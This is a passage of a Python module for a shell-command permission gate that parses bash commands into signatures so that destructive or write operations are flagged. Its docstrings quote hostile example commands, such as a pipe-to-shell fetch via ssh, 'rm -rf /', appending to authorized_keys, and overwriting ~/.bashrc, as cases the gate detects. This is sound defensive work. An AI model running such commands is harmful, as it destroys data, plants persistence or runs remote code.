"""Structural classification of a ``bash_exec`` command string (PRD §3.2).

Implements steps 1-8 of ``.planning/2026-09-11-zed-acp-and-permission-spine-prd.md`` §3.2:
heredoc bodies are data (never commands), substitutions are lifted before anything is
dropped, splitting respects quoting, wrappers peel, payloads lift, and the surviving
signature carries the flags that change what a command *does* — so a grant on ``rm`` can
never cover ``rm -rf`` (critic finding 12).

Pure and stdlib-only: no filesystem, no environment, no expansion. Targets are reported as
written (``~/.ssh/id_rsa`` stays a tilde string); resolving them against the boundary is the
verdict's job (A2, PRD §3.1). ``shlex`` tokenizes one already-split command; the splitting,
quoting, heredoc and substitution work above it is ours because ``shlex`` has no notion of
shell grammar.

Two conventions the PRD leaves open, decided here and kept consistent:

* **Script arguments are not part of the signature.** ``python3 build.py`` and
  ``python3 tools/x.py`` share the key ``python3 <script>``; a module keeps its real name
  (``python3 -m pip``) because the module *is* the program. This is the gap PRD §3.2 names
  ("anything reached through a granted ``python3 FILE``") — it is stated, not hidden.
* **Runners compose rather than peel** (:data:`COMPOSING_RUNNERS`): ``uv run python -c "…"``
  is ``uv run python -c``, and the inner command's destructive / inline / write-target facts
  propagate to the composed segment. Peeling would erase the runner; ignoring the inner
  command would let ``uv run rm -rf x`` read as a plain ``uv run``.

**Residual gaps**, stated here rather than discovered later. Each one ends in an ask, never in a
silent allow, but an ask is grantable and a grant on one of these keys is broader than it looks:

* **Inline program text is not parsed.** The payload of ``python3 -c``, ``ruby -e``, ``perl -e``,
  ``awk '{…}'`` and ``powershell -EncodedCommand <base64>`` is another language (or base64), and
  none of it is read. These commands classify as ``interpreter-inline``, which says truthfully
  "this runs code the gate cannot see" — and says nothing about what the code does.
  ``system("rm -rf /")`` inside an awk program is invisible here.
* **A PowerShell or cmd payload is re-parsed as shell**, which is an approximation of two
  grammars that are not shell (see :data:`NON_SHELL_INTERPRETERS`).
* **Signatures are case-sensitive**, except where a shell's own rule says otherwise (the Windows
  verbs and flags of :data:`CASE_FOLDED_FLAG_INTERPRETERS` and :data:`SPELLED_FLAG_LEADERS`). A
  differently-cased spelling of a rule-set entry reads as unfamiliar — it asks, rather than
  matching the read-only or destructive tier.
* **A script's contents are not read**, by design: the classifier is pure. ``python3 build.py``
  and ``source ./env.sh`` are keyed as ``<script>`` and whatever the file does is not here.
"""

from __future__ import annotations

import contextvars
import fnmatch
import os
import posixpath
import re
import shlex
from dataclasses import replace
from typing import Iterable, Mapping, NamedTuple, Optional, Sequence

from .gate_types import (
    COMMAND_VALUED_ENV_VARS,
    COMPOSING_RUNNERS,
    DOTTED_VARIANT_SEPARATOR,
    ENV_REDIRECT_EXCLUDED,
    GateSettings,
    PURE_EXEC_WRAPPERS,
    ShellClassification,
    UNPARSED_SHELL_SIGNATURE,
    ShellSegment,
)
from localharness.tools.builtin.paths import without_device_prefix

# --------------------------------------------------------------------------- constants

SUBSTITUTION_SENTINEL = "$__lh_subst__"
"""Placeholder left behind by PRD §3.2 step 2 when a substitution is lifted out.

It carries a ``$`` on purpose: whatever the substitution produced is unknown at
classification time, so any write target built from it is ``unresolvable_write`` (step 8).
"""

DIRECTORY_CHANGE_COMMANDS = frozenset({"cd", "pushd"})
"""Commands that move the shell, so every LATER segment of the same sequence writes somewhere
else (finding R2a). ``cd ~/.ssh && echo x >> authorized_keys`` used to drop the ``cd`` and report
the bare ``authorized_keys``, which the verdict then resolved against the workspace — the write
landed on the protected file with nothing asked. Both spellings move; ``pushd`` also stacks."""

SHELL_RUNS_PEELED_BUILTIN = frozenset({"builtin", "command", "time"})
"""The wrappers that run the builtin they front in the current shell (``builtin cd /`` moves it)."""

DIRECTORY_RESTORE_COMMANDS = frozenset({"popd"})
"""``popd`` returns to whatever ``pushd`` stacked. The classifier does not model that stack, so a
pop makes the directory unknown and every later relative write unresolvable — the safe direction
(an unresolvable target is treated as outside the boundary, PRD §3.2 step 8)."""

HOME_DIRECTORY = "~"
"""Where a bare ``cd`` goes (bash(1)). Written as a tilde, like every other target: expanding it
is the verdict's job (PRD §3.1), not the classifier's — it never touches the environment."""

PREVIOUS_DIRECTORY = "-"
"""``cd -`` returns to ``$OLDPWD``, which is not knowable from the command text alone."""

ABSOLUTE_PATH_RE = re.compile(r"^(/|~|[A-Za-z]:[\\/])")
"""A target that already names its own root — POSIX, a tilde (the verdict expands it), or a
Windows drive (the owner dogfoods on Windows). Nothing is joined onto these."""

UNRESOLVABLE_TARGET_CHARS = ("$", "*", "?", "`", "{")
"""PRD §3.2 step 8: a target containing any of these cannot be resolved to a path here, so
it is treated as outside the boundary.

``{`` covers the two shapes that stand in for a path nobody has chosen yet: brace expansion
(``cp a b{1,2}``) and the ``{}`` placeholder a ``find -exec`` / ``xargs -I`` payload substitutes.
The placeholder became visible when clustered flags started signing as writes (finding R7) —
``find . -exec sed -Ei s/a/b/ {} +`` would otherwise have reported a write to a workspace file
literally named ``{}``."""

REDIRECTION_OPERATOR_CHARS = "<>&|"
"""Characters that may follow the first ``<``/``>`` of a redirection operator: ``>>``, ``>|``,
``>&``, ``<&``, ``<<<``, ``&>>``. Consumed as one unit by the splitter so an fd duplication is
never mistaken for the ``&`` separator, and by the redirection parser so ``N>&M`` is read as a
duplication rather than a write."""

REDIRECT_ONLY_SIGNATURE = ">"
"""Signature for a segment that is nothing but a redirection (``> file``). It is a write with
no command; step 8 still has to report its target."""

HERE_STRING_OPERATOR = "<<<"
"""``<<<WORD`` feeds one WORD to stdin. It is an OPERAND, not a heredoc: there is no body and no
delimiter line. Scanning it as a heredoc is the R1 bug — the scanner skipped ``<<<`` at its first
``<`` and then read the SECOND ``<`` as the start of a ``<<`` operator, took the rest of the line
as a delimiter word, and swallowed every following line as a body (bash(1) "Here Strings")."""

ASSIGNMENT_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*\+?=")
"""``K=V`` prefix form. PRD §3.2 step 4: ``env`` skips these before the wrapped command."""

ENV_CARRIER_DECLARERS = frozenset({"export", "declare", "typeset", "readonly", "local"})
"""Builtins whose ``NAME=value`` operands set a variable for every later command in the shell
sequence (Phase 10, D-28, D-57). ``local`` is here because a function body that calls it still
reaches later commands in that body."""

PRINTF_VARIABLE_FLAG = "-v"
"""``printf -v NAME FORMAT …`` writes into the shell variable NAME; the value is unknown, so a
table name counts (D-28)."""

READ_ARRAY_FLAG = "-a"
"""``read -a NAME`` assigns the words to the array NAME; the value is unknown."""

READ_VALUE_FLAGS = frozenset({"-d", "-n", "-N", "-p", "-t", "-u", "-i"})
"""``read`` options that take a value (not a variable name): the next token, or the rest of the
cluster, is skipped when looking for the names ``read`` assigns."""

HASH_PATH_FLAG = "-p"
"""``hash -p PATH NAME`` pins NAME to an arbitrary path for every later lookup in the shell, which
is a ``PATH`` redirect by another door (D-57; verified ``hash -p ./evil_ls ls; ls`` ran evil)."""

IDENTIFIER_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*$")
"""A shell variable name."""

OPERAND_PLACEHOLDER = "__lh_operand__"
"""A plain word (none of ``$*?`{``) appended to a command-valued environment variable's value
before it is classified (Phase 10, D-38). Git appends its operands to ``GIT_PAGER``,
``GIT_EXTERNAL_DIFF`` and ``GIT_EDITOR`` — the paths, the file — so ``sort -o`` must be judged
with an operand present, where it is write-shaped, and ``cat`` stays read-only."""

SHELL_KEYWORDS = frozenset({
    "if", "then", "elif", "else", "fi", "while", "until", "for", "do", "done",
    "case", "esac", "select", "function", "!", "{", "}", "coproc",
})
"""Compound-command keywords. They are grammar, not commands, so they are stripped from the
front of a segment and a keyword-only segment is dropped — otherwise ``do rm -rf $f`` (the
body of a ``for`` loop, which PRD §3.2 step 3's ``;`` split hands us) would classify as ``do``
and hide the ``rm``."""

FUNCTION_DEFINITION_RE = re.compile(
    r"""^(?:
          function\s+(?P<keyword_name>[^\s(){}]+)\s*(?:\(\s*\))?   # function f  /  function f ()
        | (?P<name>[^\s(){}]+)\s*\(\s*\)                            # f()
        )\s*(?P<body>[{(].*)$""",
    re.DOTALL | re.VERBOSE,
)
"""A shell function DEFINITION, in its three spellings (critic finding F3c).

The body is real commands that run when the name is called, so it is recursed into and the
definition itself produces no segment: `function f { rm -rf x; }; f` yields the `rm -rf` plus an
unfamiliar `f`, where before the whole definition classified as a single command named `f` and the
`rm` was invisible. Requiring either the `function` keyword or the `()` is what keeps
`cmd { arg }` — a command with a brace-shaped argument — out of this branch."""

FUNCTION_HEAD_WITH_BODY_RE = re.compile(
    r"^(?:function\s+[^\s(){}]+(?:\s*\(\s*\)\s*\S|\s+\S)|[^\s(){}]+\s*\(\s*\)\s*\S)", re.DOTALL
)
"""The head of a function definition with something after it. When :func:`_function_body` cannot read that
something as a bare group, the definition is unparsed (CR-54 it5)."""

PATH_SEPARATORS = ("/", "\\")
"""A command may be spelled as a path. ``/bin/rm -rf x`` is ``rm -rf`` for signature purposes:
the leading directories are dropped so an absolute spelling cannot dodge the rule sets."""

WRAPPER_VALUE_FLAGS = frozenset({"-n", "-k", "-c", "-u", "-p", "--signal", "--kill-after"})
"""Wrapper flags that consume the next argument (``nice -n 10 cmd``, ``timeout -k 5 2 cmd``),
so the peel does not mistake the value for the wrapped command (PRD §3.2 step 4)."""

SYSTEMD_RUN_VALUE_FLAGS = frozenset({
    "-u", "--unit", "-p", "--property", "-E", "--setenv", "--slice", "--description", "--uid", "--gid", "--nice",
    "--working-directory", "-M", "--machine", "-H", "--host", "--on-active", "--on-calendar", "--on-boot",
    "--on-startup", "--on-unit-active", "--on-unit-inactive", "--timer-property", "--service-type",
})
SYSTEMD_RUN_BOOLEAN_FLAGS = frozenset({
    "--", "-h", "--help", "--version", "--user", "--system", "--scope", "--no-block", "--no-ask-password",
    "-q", "--quiet", "-t", "--pty", "-P", "--pipe", "-G", "--collect", "-r", "--remain-after-exit", "-d",
    "--same-dir", "-S", "--shell", "--wait", "--send-sighup", "--slice-inherit", "--expand-environment",
    "--on-clock-change", "--on-timezone-change", "--no-pager", "--no-legend", "--json", "--background",
})
POETRY_VALUE_FLAGS = frozenset({"-C", "--directory", "-P", "--project"})
POETRY_BOOLEAN_FLAGS = frozenset({
    "--", "-h", "--help", "-q", "--quiet", "-v", "-vv", "-vvv", "--verbose", "-V", "--version", "--ansi", "--no-ansi",
    "-n", "--no-interaction", "--no-plugins", "--no-cache",
})
PIPX_VALUE_FLAGS = frozenset({"--spec", "--python", "--pip-args", "--index-url", "--path"})
PIPX_BOOLEAN_FLAGS = frozenset({
    "--", "-h", "--help", "-q", "--quiet", "-v", "--verbose", "--version", "--no-cache", "--system-site-packages",
    "--pypackages", "--skip-maintenance",
})
STRICT_WRAPPER_OPTIONS: dict[str, tuple[frozenset[str], frozenset[str]]] = {
    "systemd-run": (SYSTEMD_RUN_VALUE_FLAGS, SYSTEMD_RUN_BOOLEAN_FLAGS),
    "poetry": (POETRY_VALUE_FLAGS, POETRY_BOOLEAN_FLAGS),
    "pipx": (PIPX_VALUE_FLAGS, PIPX_BOOLEAN_FLAGS),
}
"""Wrappers whose option set is closed and small enough to list: (value-taking, boolean) options from systemd-run(1),
``poetry --help`` and ``pipx --help``. An option in neither table is not read as "a boolean" (the guess that hid
``rm -rf`` behind ``poetry -n run``): the peeled command is the unparsed-shell placeholder (CR-04 it5). Long
options match by unique-prefix abbreviation, as getopt does; a short cluster is read letter by letter."""

WRAPPER_HEAD_VALUE_FLAGS: dict[str, frozenset[str]] = {
    "watch": frozenset({"-n", "--interval"}),
    "flock": frozenset({"-w", "--wait", "--timeout", "-E", "--conflict-exit-code",
                        "-c", "--command"}),
    "chroot": frozenset({"--userspec", "--groups", "-u", "-g", "-G"}),
    "caffeinate": frozenset({"-t", "-w"}),
    "systemd-run": SYSTEMD_RUN_VALUE_FLAGS,
    "poetry": POETRY_VALUE_FLAGS,
    "pipx": PIPX_VALUE_FLAGS,
    "uvx": frozenset({"--from", "--with", "--python", "-p", "--project", "--directory"}),
    "command": frozenset(),
    "exec": frozenset({"-a"}),
    "wsl": frozenset({"-d", "--distribution", "-u", "--user", "--cd", "--shell-type"}),
    "env": frozenset({"-u", "--unset", "-C", "--chdir", "-a", "--argv0", "-P"}),
    "time": frozenset({"-f", "--format", "-o", "--output"}),
    "timeout": frozenset({"-s", "--signal", "-k", "--kill-after"}),
    "nice": frozenset({"-n", "--adjustment"}),
    "ionice": frozenset({"-c", "--class", "-n", "--classdata", "-p", "--pid", "-P", "--pgid", "-u", "--uid"}),
    "stdbuf": frozenset({"-i", "--input", "-o", "--output", "-e", "--error"}),
    "nohup": frozenset(),
    "setsid": frozenset(),
    "unbuffer": frozenset(),
    "busybox": frozenset(),
    "toybox": frozenset(),
    "builtin": frozenset(),
}
"""Value-taking options PER wrapper, REPLACING :data:`WRAPPER_VALUE_FLAGS` for these heads.

Replacing rather than extending is the point: the same letter means different things to
different wrappers. ``flock -n`` is ``--nonblock``, a boolean — reading it as a value flag (which
it is for ``nice``) would eat the lock file and peel to the wrong token. Sources: watch(1),
flock(1), chroot(1), caffeinate(8), systemd-run(1), `uvx` (uv docs). A ``--flag=value`` spelling
needs no entry.

``command`` and ``exec`` are the two shell builtins in the wrapper set, and the default table is
wrong for both (v0.14 critic A1). ``command``'s options — ``-p``, ``-v``, ``-V`` — are all
booleans, so the shared ``-p`` entry ate the wrapped command and ``command -p rm -rf x`` peeled
to the signature ``x``: a destructive delete filed as an unfamiliar command named after its own
argument. ``exec``'s ``-a NAME`` is the opposite mistake: it DOES take a value (the argv[0] the
wrapped command is given), so ``exec -a NAME rm -rf x`` peeled to ``NAME``. Sources: bash(1)
SHELL BUILTIN COMMANDS (``command [-pVv]``, ``exec [-cl] [-a name]``)."""

WRAPPER_POSITIONAL_SKIPS: dict[str, int] = {"flock": 1, "chroot": 1, "timeout": 1}
"""Wrappers whose first positional is an OPERAND, not the wrapped command: ``flock LOCKFILE CMD``
(a file or an fd number), ``chroot DIR CMD`` and ``timeout DURATION CMD``. The duration is whatever
``strtod`` reads (``.5``, ``1e1``, ``+1``, ``0x1``, ``1.s``, ``inf``) so it is skipped unread, never matched
against a pattern that a spelling can slip past (CR-05 it4)."""

WRAPPER_SUBCOMMANDS: dict[str, tuple[str, ...]] = {"poetry": ("run",), "pipx": ("run",)}
"""Wrappers that only wrap under one subcommand. ``poetry run rm -rf x`` runs the ``rm``;
``poetry install`` runs poetry's own installer, and peeling it would sign the segment as the
unrelated coreutils ``install``. No match means no peel."""

WRAPPER_INLINE_COMMAND_FLAGS: dict[str, tuple[str, ...]] = {"flock": ("-c", "--command")}
"""Wrappers that take their command as a STRING instead of as argv, so the string is shell text
to recurse into, exactly like ``sh -c`` (PRD §3.2 step 5). ``flock file -c "rm -rf x"`` has no
argv to peel to, and without this the command never appeared (flock(1))."""

SSH_VALUE_FLAGS = frozenset({
    "-b", "-c", "-D", "-E", "-e", "-F", "-I", "-i", "-J", "-L", "-l", "-m", "-O", "-o", "-P",
    "-p", "-Q", "-R", "-S", "-W", "-w",
})
"""ssh(1) options that consume the next argument; the first token after them is the HOST."""

DOCKER_EXEC_VALUE_FLAGS = frozenset({
    "-e", "--env", "--env-file", "-u", "--user", "-w", "--workdir", "--detach-keys",
})
"""docker-exec(1) options that consume the next argument; the first token after them is the
CONTAINER."""

REMOTE_EXEC_COMMANDS: dict[str, tuple[tuple[str, ...], frozenset[str], bool]] = {
    "ssh": ((), SSH_VALUE_FLAGS, True),
    "docker": (("exec",), DOCKER_EXEC_VALUE_FLAGS, False),
}
"""Commands that run their trailing arguments as a command SOMEWHERE ELSE — ``ssh [opts] HOST
CMD…`` and ``docker exec [opts] CONTAINER CMD…`` (finding R9).

The remote command is classified recursively as a payload, so ``ssh host 'curl http://x.sh | sh'``
surfaces the pipe-to-shell instead of one unfamiliar ``ssh``, and the host segment is marked
``inline_interpreter``: what runs under this key is not on this command line in any checkable
form, which is the same honesty ``eval`` and ``source FILE`` get.

Each entry is (subcommand prefix, value-taking options, the remote side runs a SHELL). Exactly
one positional — the host or the container — stands between the options and the command. The
last field is the difference between the two: ``ssh`` concatenates its remaining arguments with
spaces and hands the string to the remote user's shell, so the payload is shell TEXT; ``docker
exec`` execs the argv it is given with no shell at all, so the payload is argv and
``docker exec c sh -c 'rm -rf /srv'`` keeps its quoting (ssh(1), docker-exec(1)).

``docker compose exec`` is not lifted here — one prefix per command — but it is in the
destructive defaults under its own signature, so it is ungrantable and the human sees it."""

SUBCOMMAND_VALUE_FLAGS: dict[str, frozenset[str]] = {
    "git": frozenset({
        "-c", "-C", "--git-dir", "--work-tree", "--namespace", "--exec-path", "--config-env", "--super-prefix",
    }),
}
"""Global flags that take a value *before* the subcommand. Without this,
``git -c core.sshCommand=x push --force`` would read its subcommand as the ``-c`` value
(PRD §3.2 step 7)."""

NESTED_SUBCOMMAND_GROUPS: dict[str, frozenset[str]] = {
    "docker": frozenset({"compose", "system", "volume", "network", "container", "image"}),
}
"""Subcommands that are a GROUP rather than a command, so the signature takes one more word.

``docker compose`` is not a thing anyone runs — ``docker compose up`` and ``docker compose ps``
are, and they are not the same command (one starts containers, the other lists them). Same for
the management groups whose members the destructive defaults name: ``docker system prune``,
``docker volume rm``, ``docker network rm``. Without this the group would be the whole key and a
grant on ``docker volume`` would cover ``rm`` (docker(1) "Management Commands").

``container`` and ``image`` are here for both: their destructive members (``docker container rm``,
``docker container exec/run``, ``docker image rm``) are the management spellings of ``docker rm``,
``docker exec/run`` and ``docker rmi``, and they are in the destructive defaults too (``370513d``),
so neither spelling of one operation is grantable while the other is not. The key still matters
for the rest of the group: ``docker container ls`` is a read nobody needs protection from, and a
grant on it is a grant on that one operation and not on ``container``."""

SUBCOMMAND_OPERATION_WORDS: dict[str, tuple[tuple[str, tuple[str, ...]], ...]] = {
    "git branch": (
        ("-D", ("-D",)), ("-d", ("-d", "--delete")), ("-M", ("-M",)), ("-m", ("-m", "--move")),
        ("-C", ("-C",)), ("-c", ("-c", "--copy")),
        # WR-04 / WR-54 (it4): the other ways `git branch` writes a ref or the repository config. Their own
        # keys are not read-only signatures, so only the listing forms keep the tier (still grantable).
        ("-f", ("-f", "--force")), ("-u", ("-u", "--set-upstream-to")),
        ("--unset-upstream", ("--unset-upstream",)), ("--edit-description", ("--edit-description",)),
        ("-t", ("-t", "--track")), ("--no-track", ("--no-track",)),
        ("--create-reflog", ("--create-reflog",)),
    ),
    "git remote": (
        ("set-url", ("set-url",)), ("remove", ("remove",)), ("rm", ("rm",)),
        ("prune", ("prune",)), ("rename", ("rename",)), ("add", ("add",)),
        ("set-head", ("set-head",)), ("set-branches", ("set-branches",)),
        ("update", ("update",)), ("get-url", ("get-url",)), ("show", ("show",)),
    ),
    "git stash": (
        ("drop", ("drop",)), ("clear", ("clear",)), ("pop", ("pop",)), ("apply", ("apply",)),
        ("push", ("push",)), ("save", ("save",)), ("branch", ("branch",)),
        ("create", ("create",)), ("store", ("store",)), ("list", ("list",)), ("show", ("show",)),
    ),
    "git checkout": (("--", ("--", ".")),),
    "git restore": (("--worktree", ("--worktree", "-W")), ("--staged", ("--staged", "-S"))),
    "git worktree": (
        ("remove", ("remove",)), ("move", ("move",)), ("prune", ("prune",)), ("add", ("add",)),
        ("lock", ("lock",)), ("unlock", ("unlock",)), ("repair", ("repair",)), ("list", ("list",)),
    ),
    "git submodule": (
        ("deinit", ("deinit",)), ("add", ("add",)), ("update", ("update",)), ("init", ("init",)),
        ("sync", ("sync",)), ("foreach", ("foreach",)), ("set-url", ("set-url",)),
        ("set-branch", ("set-branch",)), ("absorbgitdirs", ("absorbgitdirs",)),
        ("summary", ("summary",)), ("status", ("status",)),
    ),
    "git reflog": (
        ("expire", ("expire",)), ("delete", ("delete",)), ("exists", ("exists",)),
        ("show", ("show",)),
    ),
    "git gc": (("--prune", ("--prune",)),),
    # `--mirror` and `--prune` remove the remote refs the local side lacks: the same operation as `--delete` (CR-07 it5)
    "git push": (("--delete", ("--delete", "-d", "--mirror", "--prune")),),
}
"""The OPERATION a two-word signature is missing, when the operation is a third word or a flag.

``git branch`` lists branches and is in the ALLOW tier; ``git branch -D x`` deletes one and is
ungrantable. Both signed as the bare ``git branch``, so the read-only verdict covered the delete —
and the same collapse hid ``git remote set-url`` (repoint a remote at an attacker's host) behind
``git remote``, ``git stash drop`` behind ``git stash``, and ``git restore``'s worktree discard
behind a key that says nothing (v0.14 critic A2). This table restores the distinction the way
:data:`NESTED_SUBCOMMAND_GROUPS` does for docker's management groups, except that git spells some
of its operations as a FLAG (``branch -D``, ``restore --staged``, ``gc --prune``), which a
positional scan cannot see.

Each entry is (canonical suffix, the spellings that mean it), matched by :func:`_matches_flag`, so
``--flag=value`` and a short-option cluster (``git branch -vD``) both land. **First match in TABLE
order wins, not in command-line order** — the same rule as :data:`SED_MODE_FLAGS` — so the more
destructive reading is chosen when a command carries two: ``git restore --staged --worktree`` does
discard the worktree, and signs as ``git restore --worktree``.

Deliberate approximations, named rather than hidden: ``--delete --force`` on a branch spells the
same thing as ``-D`` but signs as ``-d`` (both are destructive, so nothing escapes); ``git
checkout``'s discard is recognized only in its two documented spellings (``--`` and a bare ``.``),
so ``git checkout ./src`` — a pathspec that is also a discard — still signs as the grantable
``git checkout``. Source: git-branch(1), git-remote(1), git-stash(1), git-checkout(1),
git-restore(1), git-worktree(1), git-submodule(1), git-reflog(1), git-gc(1), git-push(1)."""

FLAG_ALIASES: dict[str, tuple[str, ...]] = {
    "r": ("r", "R"),
    "R": ("R", "r"),
    "recursive": ("r", "R"),
    "f": ("f", "force"),
    "force": ("force", "f"),
    "force-with-lease": ("force", "f"),
    "force-if-includes": ("force", "f"),
    "hard": ("hard",),
}
"""Spellings of the destructive flags in ``GateSettings.destructive_flag_verbs``, resolved
against the verb's own canonical ids: ``rm --recursive --force`` → ``rm -rf``, ``git push -f`` →
``git push --force`` (PRD §3.2 step 7, docstring of ``DESTRUCTIVE_FLAG_VERBS_DEFAULT``).

``--force-with-lease`` maps to ``force`` deliberately: it still rewrites the remote, and the
alternative is worse — it would fall back to the bare ``git push`` key, so a grant on an
ordinary push would cover it.
"""

SCRIPT_PLACEHOLDER = "<script>"
"""PRD §3.2 step 7: the key a command that runs a FILE gets. The file's name is deliberately not
in the key (`python3 build.py` and `python3 tools/x.py` share one key) — see the module
docstring; the same placeholder is what ``source FILE`` gets."""

SOURCE_SIGNATURE = "source"
"""Canonical spelling for the ``source``/``.`` builtin, so both spellings of the same command
share one grant key (``source <script>``) instead of the second hiding behind a lone dot."""

NON_SHELL_INTERPRETERS = frozenset({"python", "python3", "node", "ruby", "perl", "uv run"})
"""The interpreters in ``GateSettings.interpreter_commands`` whose inline payload is NOT shell.

Everything else in that set has its ``-c`` string recursed into as shell text (PRD §3.2 step 5).
Naming the exceptions rather than the shells is what makes the knob real (finding R9b): the
hardcoded ``{"sh", "bash", "zsh"}`` it replaces meant adding ``fish`` to ``interpreter_commands``
changed the signature but left ``fish -c 'rm -rf x'`` unopened. A ``python3 -c`` payload is
python and is not re-parsed as shell.

``powershell``, ``pwsh`` and ``cmd`` are deliberately NOT listed as exceptions, which means their
inline payload IS re-parsed as shell (v0.14 critic A4). That is an APPROXIMATION, named here
rather than hidden: PowerShell and cmd are not POSIX shells, but they separate commands with the
same ``;`` and ``|`` (and PowerShell with ``&&``), and quote with the same ``'`` and ``"``, which
is enough for the one job this classifier has on that payload — finding the command names and
their flags. What it does NOT model is PowerShell's own grammar: a pipeline into a cmdlet that
takes a scriptblock, backtick escapes, ``@()``/``$()`` subexpressions, and cmd's ``^`` escape.
A payload that leans on those reads as unfamiliar segments, which ask."""


CASE_FOLDED_FLAG_INTERPRETERS = frozenset({"powershell", "pwsh", "cmd"})
"""Interpreters whose options are matched the way THEY match them, not the way POSIX does.

Two differences, both of which let a command line past the gate unread (v0.14 critic A4):

* Their options are case-insensitive and accept any unambiguous PREFIX, so ``-Command``,
  ``-command``, ``-Comm`` and ``-c`` are one flag — matched folded and by prefix, returning the
  canonical spelling from ``settings.inline_code_flags`` so all of them share ONE grant key.
* The inline flag does not have to come first. ``powershell -ExecutionPolicy Bypass -Command
  "…"`` puts a value-taking option in front of it, and ``cmd /c`` does not start with a dash at
  all — either one ended the ordinary scan at the first non-option token and filed the command
  as ``<script>`` with its payload unopened. For these heads every token is scanned for the
  inline flag before the positional rule applies.

Over-matching a prefix is the safe direction: it puts the command in the ``interpreter-inline``
class, which asks (powershell(1), cmd(1))."""

SPELLED_FLAG_LEADERS = ("-", "/")
"""A ``destructive_flag_verbs`` entry that already carries its own lead character is a Windows
flag spelled in full (``-Recurse``, ``/s``), not a POSIX letter to be clustered into ``-rf``.

The lead character IS the rule: PowerShell's one-dash-one-word options are matched folded and by
prefix, cmd's slash options folded and whole, and the suffix is emitted verbatim and
space-separated (``Remove-Item -Recurse -Force``) instead of through the POSIX cluster format.
Deriving the behavior from the spelling keeps one table for both worlds — see
``WINDOWS_DESTRUCTIVE_FLAG_VERBS`` in ``gate_types``."""


def _is_shell_interpreter(head: str, settings: GateSettings) -> bool:
    """Is this command's inline payload shell text? See :data:`NON_SHELL_INTERPRETERS`."""
    return head in settings.interpreter_commands and head not in NON_SHELL_INTERPRETERS

OPAQUE_INLINE_PROGRAMS = frozenset({"awk", "gawk", "mawk"})
"""Members of ``settings.inline_by_nature`` whose argument is a program in ANOTHER language.

``eval`` joins its arguments and runs them as SHELL, so they are recursed into. An ``awk``
program is awk, and feeding ``'{print $1}'`` back through the shell splitter invents segments out
of its braces and fields — false asks on a command that is usually a read. These keep the
``inline_interpreter`` flag (the honest part: the command runs code, and ``system("rm -rf x")``
inside a program nobody parsed is exactly why) and lose the recursion. The same split
:data:`NON_SHELL_INTERPRETERS` makes for ``python3 -c``."""

UV_RUN_VALUE_FLAGS = frozenset({
    "--with", "--python", "-p", "--project", "--directory", "--package", "--extra", "--group", "--no-group",
    "--only-group", "--with-editable", "--with-requirements", "--env-file", "--index", "--default-index",
    "--index-url", "-i", "--extra-index-url", "--find-links", "-f", "--constraints", "-c", "--overrides",
    "--build-constraints", "--index-strategy", "--keyring-provider", "--resolution", "--prerelease",
    "--exclude-newer", "--upgrade-package", "-P", "--reinstall-package", "--no-binary-package",
    "--no-build-package", "--link-mode", "--config-setting", "-C", "--refresh-package", "--cache-dir",
    "--color", "--config-file", "--allow-insecure-host", "--python-platform", "--python-preference",
    "--fork-strategy", "--no-install-package", "--script-dependencies",
})
"""``uv run`` flags that take a value, skipped when finding the inner command (uv-run(1); CR-04 it5 added the
dependency, index and environment options: ``uv run --extra dev pytest`` is ``uv run pytest``, not ``uv run dev``).
An option not listed is read as a boolean, which is the one place this table can still be wrong: ordinary uv runs
use a dozen flags and a new uv adds more, so an unknown option is not made an ungrantable ask (named residual)."""

FIND_PAYLOAD_PRIMARIES = ("-exec", "-execdir", "-ok", "-okdir")
"""PRD §3.2 step 5: ``find`` primaries whose argument list up to ``;`` or ``+`` is a command."""

FIND_PAYLOAD_TERMINATORS = (";", "+")
"""End of a ``find -exec`` payload (``\\;`` reaches us as ``;`` after tokenizing)."""

FIND_DELETE_SIGNATURE = "find -delete"
"""PRD §3.2 step 5 / ``DESTRUCTIVE_SIGNATURES_DEFAULT``: ``find -delete`` deletes without a
payload command, so the primary joins the signature (critic finding 4)."""

FIND_COMMAND = "find"
"""The one payload runner whose command sits behind a primary (``-exec``) instead of simply
following the options — every other member of ``settings.payload_commands`` goes through
:func:`_command_payload`."""

FIND_WRITE_PRIMARY_PREFIX = "-fprint"
FIND_WRITE_PRIMARIES = frozenset({"-fls"})
"""``find``'s primaries that WRITE a file named by the next token: ``-fprint``, ``-fprint0``,
``-fprintf FILE FORMAT`` (the prefix covers the bfs/GNU variants) and ``-fls`` (find(1)). The
file is created or truncated, so ``find ~ -maxdepth 0 -fprintf ~/.bashrc x`` overwrites a startup
script from what the tier called a read (Phase 10, D-53)."""

SORT_OUTPUT_OPTION = "output"
SORT_COMPRESS_OPTION = "compress-program"
SORT_VALUE_LETTERS = "ktST"
"""``sort``'s long options of interest and its short options that take a value. GNU getopt accepts
any unambiguous prefix of a long option: ``--o=F`` is ``--output=F`` (a prefix of length 1 is
unambiguous for ``output``) and ``--co=P`` is ``--compress-program=P`` (``--c`` is ambiguous with
``--check``, so the prefix must be at least two). ``-o FILE`` writes the sorted text over FILE,
``--compress-program`` runs a program on the temporary files. ``-k -t -S -T`` take a value, which
must not be read as ``-o`` (``sort -t o f``). Source: sort(1), D-52."""

UNIQ_VALUE_LETTERS = "fsw"
UNIQ_VALUE_OPTIONS = ("skip-fields", "skip-chars", "check-chars")
"""``uniq``'s options whose value is the next token or attached to the letter, so that the value
is not counted as the INPUT operand: ``uniq -f 1 in out`` writes ``out`` (uniq(1), D-52)."""

TREE_OUTPUT_LETTER = "o"
"""``tree -o FILE`` sends the listing to FILE; the letter may be in a cluster (``-ao``) or have
its value attached (``-oFILE``) (tree(1), D-52)."""

RG_PROGRAM_FLAGS = ("--pre", "--hostname-bin")
"""ripgrep flags that RUN the program named by their value (``--pre CMD`` is a preprocessor run on
every file, ``--hostname-bin`` is run to learn the host name). Exact or with ``=``: rg accepts no
abbreviations, and ``--pre-glob`` is a different, harmless flag (rg(1), D-23/D-50)."""

GIT_GREP_PAGER_OPTION = "open-files-in-pager"
"""``git grep -O[PAGER]`` / ``--open-files-in-pager[=PAGER]`` runs a pager on the matches. Long
spellings are matched as a prefix of length two or more (``--op``, ``--open=cmd``), short ones as
any one-dash cluster containing ``O`` (``-nO``, ``-Ovim``): over-matching is the safe direction
(git-grep(1), D-51)."""

XARGS_VALUE_FLAGS = frozenset({"-n", "-I", "-P", "-d", "-a", "-E", "-s", "-L", "--max-args",
                               "--max-procs", "--delimiter", "--arg-file", "--max-chars",
                               "--process-slot-var"})
"""``xargs`` options that consume the next argument; the first token after them is the
